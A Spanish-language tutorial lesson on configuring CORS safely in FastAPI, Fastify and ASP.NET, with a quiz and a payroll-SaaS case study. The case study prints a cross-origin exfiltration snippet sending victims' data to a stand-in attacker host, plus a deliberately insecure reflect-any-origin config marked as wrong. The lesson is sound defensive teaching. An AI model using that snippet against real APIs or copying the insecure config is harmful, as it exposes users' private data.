---
id: apis-cors
titulo: CORS sin abrir la puerta a cualquier sitio
area: apis
nivel: semi-mid
orden: 4
minutos: 35
resumen: Entiende la política de mismo origen, qué hace realmente el navegador en un preflight, cómo configurar CORS con credenciales en FastAPI, Fastify y ASP.NET, y qué configuraciones convierten tu API en un buffet para sitios maliciosos.
escenario: "SaaS de nómina: CORS que reflejaba cualquier Origin con cookies"
tags: [cors, preflight, navegador, cookies, same-origin]
requisitos: [apis-rest-primera-api, seguridad-sesiones-cookies]
glosario:
  - termino: Origen (origin)
    definicion: Combinación exacta de esquema, host y puerto, por ejemplo https://app.mitienda.co:443. Cambiar cualquiera de los tres es otro origen.
  - termino: Same-Origin Policy
    definicion: Regla del navegador que impide que un script de un origen lea respuestas de otro origen, salvo que el servidor lo autorice con CORS.
  - termino: Preflight
    definicion: Petición OPTIONS automática que el navegador envía antes de una petición "no simple" para preguntar si el servidor permite el método, los headers y el origen.
  - termino: Credenciales (en CORS)
    definicion: Cookies, autenticación HTTP y certificados de cliente. Solo viajan entre orígenes si el cliente usa credentials include y el servidor responde Access-Control-Allow-Credentials true.
quiz:
  - pregunta: ¿Qué protege realmente CORS?
    opciones: ["Al servidor de peticiones de bots", "A los usuarios: impide que un sitio ajeno lea respuestas de tu API usando el navegador del usuario", "Cifra las peticiones", "Evita los ataques de inyección SQL"]
    correcta: 1
    explicacion: CORS es una relajación controlada de la Same-Origin Policy en el navegador. curl, Postman o un bot ignoran CORS por completo.
  - pregunta: ¿Por qué es grave reflejar el header Origin en Access-Control-Allow-Origin junto con Allow-Credentials true?
    opciones: ["Porque es lento", "Porque cualquier sitio puede hacer peticiones autenticadas con las cookies del usuario y leer la respuesta", "Porque rompe el preflight", "No es grave si usas HTTPS"]
    correcta: 1
    explicacion: Equivale a decir "confío en todos los sitios del mundo con las sesiones de mis usuarios". Un sitio malicioso puede leer datos privados.
  - pregunta: El frontend hace fetch con método PUT y header Authorization. ¿Qué ocurre antes de enviar el PUT?
    opciones: ["Nada, se envía directo", "El navegador envía un OPTIONS de preflight y solo manda el PUT si la respuesta lo permite", "El servidor envía un OPTIONS al navegador", "Se descarga un certificado"]
    correcta: 1
    explicacion: PUT y el header Authorization no son "simples", así que el navegador primero pregunta con OPTIONS.
  - pregunta: Validas el origen con origin.endsWith("mitienda.co"). ¿Qué origen malicioso pasaría?
    opciones: ["https://mitienda.co", "https://app.mitienda.co", "https://evilmitienda.co", "Ninguno"]
    correcta: 2
    explicacion: endsWith sin el punto acepta dominios que el atacante puede registrar. Parsea la URL y compara hostname === "mitienda.co" o endsWith(".mitienda.co").
---

## La idea

Imagina que tu banco y un sitio de memes están abiertos en pestañas del mismo navegador. El sitio de memes ejecuta JavaScript. ¿Debería poder hacer `fetch("https://mibanco.co/api/saldo")` y **leer** la respuesta usando tu sesión? Obviamente no.

Esa protección es la **Same-Origin Policy** (SOP): el navegador no deja que un script lea respuestas de otro origen. **CORS** (*Cross-Origin Resource Sharing*) es el mecanismo para que tu servidor diga: "a estos orígenes concretos sí les permito leer mis respuestas". Es una **lista de invitados**, no un candado: si invitas a todo el mundo, el candado deja de existir.

::: info
CORS lo aplica **el navegador**, no el servidor. Tu API responde igual a todos; el navegador decide si entrega la respuesta al JavaScript. Por eso curl y Postman "no tienen problemas de CORS": no son navegadores.
:::

## Cómo funciona

### Qué es un origen

| URL A | URL B | ¿Mismo origen? | Por qué |
|---|---|---|---|
| `https://app.nomina.co` | `https://app.nomina.co/api` | Sí | Ruta no importa |
| `https://app.nomina.co` | `http://app.nomina.co` | No | Esquema distinto |
| `https://app.nomina.co` | `https://api.nomina.co` | No | Host distinto (aunque sea el mismo *site*) |
| `https://app.nomina.co` | `https://app.nomina.co:8443` | No | Puerto distinto |

::: tip Same-origin vs same-site
`app.nomina.co` y `api.nomina.co` son **orígenes distintos** pero el **mismo site** (comparten dominio registrable). Esto importa para las cookies `SameSite`: una cookie `SameSite=Lax` sí viaja de `app` a `api`, pero el navegador igual aplica CORS para dejar leer la respuesta.
:::

### Peticiones simples vs con preflight

Una petición es **simple** (sin preflight) solo si cumple todo esto:

- Método `GET`, `HEAD` o `POST`.
- Solo headers "seguros" (`Accept`, `Accept-Language`, `Content-Language`, `Content-Type`).
- `Content-Type` es `text/plain`, `multipart/form-data` o `application/x-www-form-urlencoded`.

Cualquier otra (un `PUT`, un `Authorization`, un `Content-Type: application/json`) dispara un **preflight**: el navegador pregunta primero con `OPTIONS`.

```mermaid
sequenceDiagram
    participant JS as JS en https://app.nomina.co
    participant N as Navegador
    participant API as https://api.nomina.co
    JS->>N: fetch PUT /empleados/7 (JSON, credentials include)
    N->>API: OPTIONS /empleados/7<br/>Origin: https://app.nomina.co<br/>Access-Control-Request-Method: PUT<br/>Access-Control-Request-Headers: content-type
    API-->>N: 204<br/>Access-Control-Allow-Origin: https://app.nomina.co<br/>Access-Control-Allow-Methods: GET, POST, PUT, DELETE<br/>Access-Control-Allow-Headers: content-type<br/>Access-Control-Allow-Credentials: true<br/>Access-Control-Max-Age: 7200
    Note over N: ¿Origen, método y headers permitidos? Sí
    N->>API: PUT /empleados/7 + Cookie: sesion=...
    API-->>N: 200 + Access-Control-Allow-Origin: https://app.nomina.co<br/>Access-Control-Allow-Credentials: true<br/>Vary: Origin
    N-->>JS: Entrega la respuesta
```

Si el preflight no autoriza, el navegador **no envía** la petición real y el JS recibe un `TypeError: Failed to fetch` (el detalle solo aparece en la consola).

::: cuidado Las peticiones simples sí llegan al servidor
En una petición simple no hay preflight: el navegador **la envía** y solo después decide si el JS puede leer la respuesta. Es decir, un formulario de otro sitio puede hacer `POST` a tu API con las cookies del usuario. CORS no lo impide: eso es **CSRF**, y se frena con cookies `SameSite` y tokens anti-CSRF (ver [sesiones y cookies](#/leccion/seguridad-sesiones-cookies)).
:::

### Los headers de respuesta

| Header | Para qué | Detalle |
|---|---|---|
| `Access-Control-Allow-Origin` | Qué origen puede leer | Un solo origen o `*`. **No** acepta listas. |
| `Access-Control-Allow-Credentials` | Permite cookies/credenciales | Si es `true`, `Allow-Origin` **no puede** ser `*` |
| `Access-Control-Allow-Methods` | Métodos permitidos (preflight) | |
| `Access-Control-Allow-Headers` | Headers permitidos (preflight) | |
| `Access-Control-Expose-Headers` | Headers de respuesta que el JS puede leer | Por defecto solo los "seguros"; `Location`, `X-Request-Id` necesitan exponerse |
| `Access-Control-Max-Age` | Segundos que el navegador cachea el preflight | Chrome limita a 7200 (2 h) |
| `Vary: Origin` | Avisa a cachés/CDN que la respuesta depende del Origin | Sin esto, un CDN puede servir el header de un origen a otro |

Como `Allow-Origin` no acepta listas, el servidor **compara** el `Origin` recibido contra su lista permitida y, si coincide, lo devuelve. Las librerías lo hacen por ti.

## Implementación

API en `api.nomina.co` consumida por `app.nomina.co` (producción) y `localhost:5173` (desarrollo), con cookies de sesión. Los orígenes vienen de configuración, no del código.

::: code
```python app/main.py
import os

from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware

app = FastAPI()

# CORS_ORIGINS="https://app.nomina.co,http://localhost:5173"
ORIGENES = [o.strip() for o in os.environ["CORS_ORIGINS"].split(",") if o.strip()]
assert "*" not in ORIGENES, "Con credenciales nunca se usa '*'"

app.add_middleware(
    CORSMiddleware,
    allow_origins=ORIGENES,              # lista exacta, comparación literal
    allow_credentials=True,              # permite cookies de sesión
    allow_methods=["GET", "POST", "PUT", "PATCH", "DELETE"],
    allow_headers=["Content-Type", "X-CSRF-Token", "X-Request-Id"],
    expose_headers=["Location", "X-Request-Id"],  # que el JS pueda leerlos
    max_age=7200,                        # cachea el preflight 2 horas
)
# Starlette agrega 'Vary: Origin' automáticamente cuando la lista no es '*'.


@app.get("/empleados/{empleado_id}")
async def obtener(empleado_id: int):
    return {"id": empleado_id, "nombre": "Ana"}
```
```ts src/server.ts
// npm i fastify @fastify/cors
import Fastify from 'fastify'
import cors from '@fastify/cors'

const app = Fastify({ logger: true })

// CORS_ORIGINS="https://app.nomina.co,http://localhost:5173"
const ORIGENES = new Set(
  (process.env.CORS_ORIGINS ?? '').split(',').map((o) => o.trim()).filter(Boolean),
)
if (ORIGENES.has('*')) throw new Error("Con credenciales nunca se usa '*'")

await app.register(cors, {
  // Función: decide por petición. Sin Origin (curl, server-to-server) no se agregan headers CORS.
  origin: (origin, cb) => {
    if (!origin) return cb(null, false)
    cb(null, ORIGENES.has(origin)) // true -> refleja ESE origen; false -> sin headers CORS
  },
  credentials: true,
  methods: ['GET', 'POST', 'PUT', 'PATCH', 'DELETE'],
  allowedHeaders: ['Content-Type', 'X-CSRF-Token', 'X-Request-Id'],
  exposedHeaders: ['Location', 'X-Request-Id'],
  maxAge: 7200,
})

app.get('/empleados/:id', async (req) => ({ id: (req.params as { id: string }).id, nombre: 'Ana' }))

await app.listen({ port: 3000 })
```
```csharp Program.cs
var builder = WebApplication.CreateBuilder(args);

// appsettings.json: "Cors": { "Origenes": [ "https://app.nomina.co" ] }
// En desarrollo, appsettings.Development.json agrega "http://localhost:5173".
var origenes = builder.Configuration.GetSection("Cors:Origenes").Get<string[]>() ?? [];
if (origenes.Contains("*")) throw new InvalidOperationException("Con credenciales nunca se usa '*'");

builder.Services.AddCors(o => o.AddPolicy("web", p => p
    .WithOrigins(origenes)                  // comparación exacta
    .AllowCredentials()                     // cookies de sesión
    .WithMethods("GET", "POST", "PUT", "PATCH", "DELETE")
    .WithHeaders("Content-Type", "X-CSRF-Token", "X-Request-Id")
    .WithExposedHeaders("Location", "X-Request-Id")
    .SetPreflightMaxAge(TimeSpan.FromHours(2))));

var app = builder.Build();

app.UseCors("web"); // antes de autenticación y de los endpoints

app.MapGet("/empleados/{id:int}", (int id) => new { id, nombre = "Ana" });

app.Run();
```
:::

### Del lado del frontend

```ts src/api.ts
// credentials: 'include' es lo que hace viajar las cookies entre orígenes.
const r = await fetch('https://api.nomina.co/empleados/7', {
  method: 'PUT',
  credentials: 'include',
  headers: { 'Content-Type': 'application/json', 'X-CSRF-Token': csrfToken },
  body: JSON.stringify({ salario: 3_500_000 }),
})
```

### Subdominios dinámicos sin caer en la trampa

Si cada cliente tiene su subdominio (`acme.nomina.co`, `zeta.nomina.co`), no puedes listarlos todos. Valida **parseando** la URL, no con `endsWith` o regex sin anclar:

```ts src/origen.ts
const DOMINIO = 'nomina.co'

export function origenPermitido(origin: string | undefined): boolean {
  if (!origin) return false
  let url: URL
  try {
    url = new URL(origin)
  } catch {
    return false // "null" u otros valores raros
  }
  return (
    url.protocol === 'https:' &&
    url.port === '' &&
    (url.hostname === DOMINIO || url.hostname.endsWith('.' + DOMINIO)) // el punto es clave
  )
}
```

En .NET existe `SetIsOriginAllowedToAllowWildcardSubdomains()` con `WithOrigins("https://*.nomina.co")`, y en FastAPI `allow_origin_regex=r"https://[a-z0-9-]+\.nomina\.co"` (Starlette usa `fullmatch`, así que queda anclada).

::: peligro Subdominio permitido = subdominio con poder
Si confías en `*.nomina.co`, cualquier XSS o *subdomain takeover* en **cualquier** subdominio (un blog viejo, un landing en un servicio abandonado) se convierte en acceso de lectura a tu API con las sesiones de los usuarios. Permite solo los subdominios que realmente sirven tu frontend.
:::

## Escenario real

**SaaS de nómina para pymes, Medellín, 900 empresas.** La API en Express tenía esta configuración, copiada de un Stack Overflow para "arreglar el error de CORS" un viernes en la noche:

```ts src/inseguro.ts
// NO HAGAS ESTO
app.use(cors({ origin: true, credentials: true })) // origin: true = refleja CUALQUIER Origin
```

Un investigador de seguridad montó una página en un dominio propio con este código y se lo mandó a una contadora que usaba la plataforma:

```js
// En https://sitio-del-atacante.com
fetch('https://api.nomina.co/empleados?limite=500', { credentials: 'include' })
  .then((r) => r.json())
  .then((datos) => navigator.sendBeacon('https://sitio-del-atacante.com/robo', JSON.stringify(datos)))
```

Como la API devolvía `Access-Control-Allow-Origin: https://sitio-del-atacante.com` y `Allow-Credentials: true`, y la cookie de sesión tenía `SameSite=None` (porque "con Lax no funcionaba el iframe del portal"), el navegador entregó los salarios, cédulas y cuentas bancarias de 500 empleados al sitio del atacante. Reportado por *bug bounty*, sin explotación conocida, pero con obligación de revisar el incidente frente a la ley de Habeas Data.

**Lo que hicieron:**

1. Lista explícita de orígenes desde variables de entorno por ambiente; `localhost` solo en desarrollo.
2. Cookie de sesión con `SameSite=Lax`, `HttpOnly`, `Secure`; el portal embebido pasó a usar un token de corta duración en vez de la cookie.
3. Una prueba automatizada que manda `Origin: https://evil.example` y falla si la respuesta trae `Access-Control-Allow-Origin`.
4. Revisión de todos los subdominios del DNS: había un `promo.nomina.co` apuntando a un bucket eliminado (riesgo de *takeover*).

```bash
# Prueba rápida de configuración CORS
curl -s -o /dev/null -D - https://api.nomina.co/empleados \
  -H "Origin: https://evil.example" | grep -i "access-control" \
  && echo "MAL: refleja orígenes no permitidos" || echo "OK"
```

## Cuándo usarlo y cuándo no

::: usar
- Cuando tu frontend (SPA) vive en un origen distinto al de la API y el navegador la llama directamente.
- Con lista explícita de orígenes por ambiente, y `credentials` solo si de verdad usas cookies.
- `Access-Control-Allow-Origin: *` **sin credenciales** para APIs verdaderamente públicas (datos abiertos, catálogo público, fuentes, imágenes).
:::

::: evitar
- Para APIs que solo llaman otros servidores: si no hay navegador, no hace falta CORS; no lo actives.
- Si puedes servir frontend y API bajo el **mismo origen** (`app.nomina.co` y `app.nomina.co/api` vía proxy o BFF): desaparece CORS y su complejidad. Ver [SSR, BFF y gateway](#/leccion/apis-ssr-bff-gateway).
- Como "seguridad" de la API: CORS no autentica ni autoriza nada.
:::

| Situación | Configuración |
|---|---|
| SPA + API mismo origen (proxy) | Sin CORS |
| SPA + API en subdominio con cookies | Lista exacta + `credentials` + `SameSite=Lax` + CSRF token |
| SPA + API con token en header (sin cookies) | Lista exacta, sin `credentials` |
| API pública de solo lectura | `*` sin credenciales |
| API servidor a servidor | Sin CORS |

## Errores comunes

- **`origin: true` / reflejar el Origin** "porque así funciona". Funciona para todo el mundo, incluidos los atacantes.
- **Permitir `null`** como origen. Lo envían iframes con `sandbox`, archivos locales y redirecciones; un atacante lo fabrica fácil.
- **Regex sin anclar o `endsWith` sin punto**: `nomina.co.evil.com`, `evilnomina.co`.
- **Olvidar `Vary: Origin`** cuando hay CDN o caché: un usuario recibe la respuesta cacheada con el `Allow-Origin` de otro origen y "a veces falla CORS".
- **Autenticación antes de CORS en el pipeline**: el preflight `OPTIONS` no lleva credenciales, recibe 401 y el navegador bloquea todo. CORS va primero.
- **Pensar que el error de CORS es del backend** cuando en realidad el servidor devolvió 500: sin headers CORS en la respuesta de error, el navegador muestra "CORS error". Mira la pestaña Network.
- **No exponer headers**: el frontend no puede leer `Location` o `X-Request-Id` aunque lleguen.

## Seguridad

::: peligro Configuraciones peligrosas (en orden de gravedad)
1. Reflejar cualquier `Origin` + `Allow-Credentials: true`: cualquier sitio lee datos privados de tus usuarios.
2. Permitir `null` + credenciales: igual de grave, solo un poco más difícil de explotar.
3. Comodines de subdominio + un subdominio vulnerable (XSS o takeover).
4. Orígenes `http://` en producción: un atacante en la misma red (Wi-Fi de aeropuerto) inyecta el script.
5. `localhost` permitido en producción: cualquier app maliciosa local en el equipo del usuario puede leer tu API.
:::

::: info Private Network Access
Los navegadores basados en Chromium están endureciendo las peticiones desde sitios públicos hacia IPs privadas (`192.168.x.x`, `localhost`). Si tienes paneles internos que una web pública llama, espera preflights adicionales y revisa la documentación de Private Network Access.
:::

## Checklist

- [ ] Mis orígenes permitidos vienen de configuración por ambiente y no incluyen `*`, `null` ni `localhost` en producción.
- [ ] Si uso cookies, `Allow-Credentials: true` va con una lista exacta y las cookies son `SameSite=Lax` o `Strict`.
- [ ] Tengo una prueba automática que envía un `Origin` malicioso y verifica que no se refleja.
- [ ] El middleware de CORS está antes de la autenticación y los errores 4xx/5xx también llevan headers CORS.
- [ ] Expuse con `Expose-Headers` los headers que el frontend necesita leer.
- [ ] Revisé si puedo eliminar CORS sirviendo frontend y API bajo el mismo origen.

## Para profundizar

- [MDN — Cross-Origin Resource Sharing (CORS)](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS)
- [Fetch Standard — CORS protocol](https://fetch.spec.whatwg.org/#http-cors-protocol)
- [PortSwigger — CORS vulnerabilities](https://portswigger.net/web-security/cors)
- [ASP.NET Core — Enable CORS](https://learn.microsoft.com/aspnet/core/security/cors)
